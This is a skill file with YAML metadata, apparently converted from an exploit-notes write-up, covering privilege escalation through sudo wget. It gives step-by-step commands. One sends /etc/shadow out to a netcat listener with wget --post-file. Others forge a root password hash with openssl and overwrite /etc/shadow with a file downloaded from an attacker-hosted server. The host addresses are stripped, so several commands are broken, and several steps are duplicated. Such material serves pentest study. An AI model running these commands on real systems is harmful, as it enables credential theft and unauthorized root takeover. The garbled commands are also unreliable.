---
id: challenge-sudo-wget-privilege-escalation-3894d9
name: sudo wget privilege escalation
description: If we can execute "wget" as root, we may be able to escalate privileges.
category: pwn
triggers: [sudo wget privilege escalation, mitigations, unknown, sudo, wget, privilege, escalation]
tools: [wget, netcat, python, file, openssl]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-df5aa082864c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo wget privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-df5aa082864c.json` (`TECH-67AAD22DA2A2CCFD`)
**Source validation:** `imported`

## When to use

- sudo wget privilege escalation
- mitigations
- Unknown

## Steps

### 1. Investigation

If we can execute "wget" as root, we may be able to escalate privileges.

```bash
sudo -l

(root) NOPASSWD: /usr/bin/wget
```

### 2. 1. Get the Content of /etc/shadow

To see the content of /etc/shadow, we can use netcat listener. So First, start a listener in local machine. In target machine, display the contents of the "/etc/shadow" to the local machine using the following command. We should see the content in our local machine via netcat listener. Copy the content.

```bash
nc -lvnp 4444
```

### 3. 1. Get the Content of /etc/shadow (command 2)

To see the content of /etc/shadow, we can use netcat listener. So First, start a listener in local machine. In target machine, display the contents of the "/etc/shadow" to the local machine using the following command. We should see the content in our local machine via netcat listener. Copy the content.

```bash
sudo /usr/bin/wget --post-file=/etc/shadow  4444
```

### 4. 2. Create a New Shadow File

We create a new shadow file in local. The shadow file will be stored into the target /etc/shadow later. In vim editor (or nano, vi, etc.), paste the content of /etc/shadow which we've copied in the previous section.

```bash
vim shadow.txt
```

### 5. 3. Create a New Root User Password and Add to Shadow File

Generate a new hash password for a new root user in local machine. Copy the generated password and paste it at the password of the root user into the "shadow.txt". As a result, the contents of the "shadow.txt" should look like this:

```bash
# -6: SHA512
openssl passwd -6 -salt 'salt' 'password'
```

**Expected:** root:$6$salt$IxDD...DCy.g.:18195:0:99999:7::: ...

### 6. 4. Transfer the Content of the Shadow File

To put the shadow.txt into the target machine, start web server for hosting this file. Download this file into the /etc/shadow in remote machine. To do that, we need to run it as root. Finally, you can switch to the root user with the password we've created.

```bash
python3 -m http.server 8000
```

### 7. 4. Transfer the Content of the Shadow File (command 2)

To put the shadow.txt into the target machine, start web server for hosting this file. Download this file into the /etc/shadow in remote machine. To do that, we need to run it as root. Finally, you can switch to the root user with the password we've created.

```bash
sudo /usr/bin/wget http://:8000/shadow.txt -O /etc/shadow
```

### 8. 4. Transfer the Content of the Shadow File (command 3)

To put the shadow.txt into the target machine, start web server for hosting this file. Download this file into the /etc/shadow in remote machine. To do that, we need to run it as root. Finally, you can switch to the root user with the password we've created.

```bash
su root
```

## Placeholders to review

`NOPASSWD`, `SHA512`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
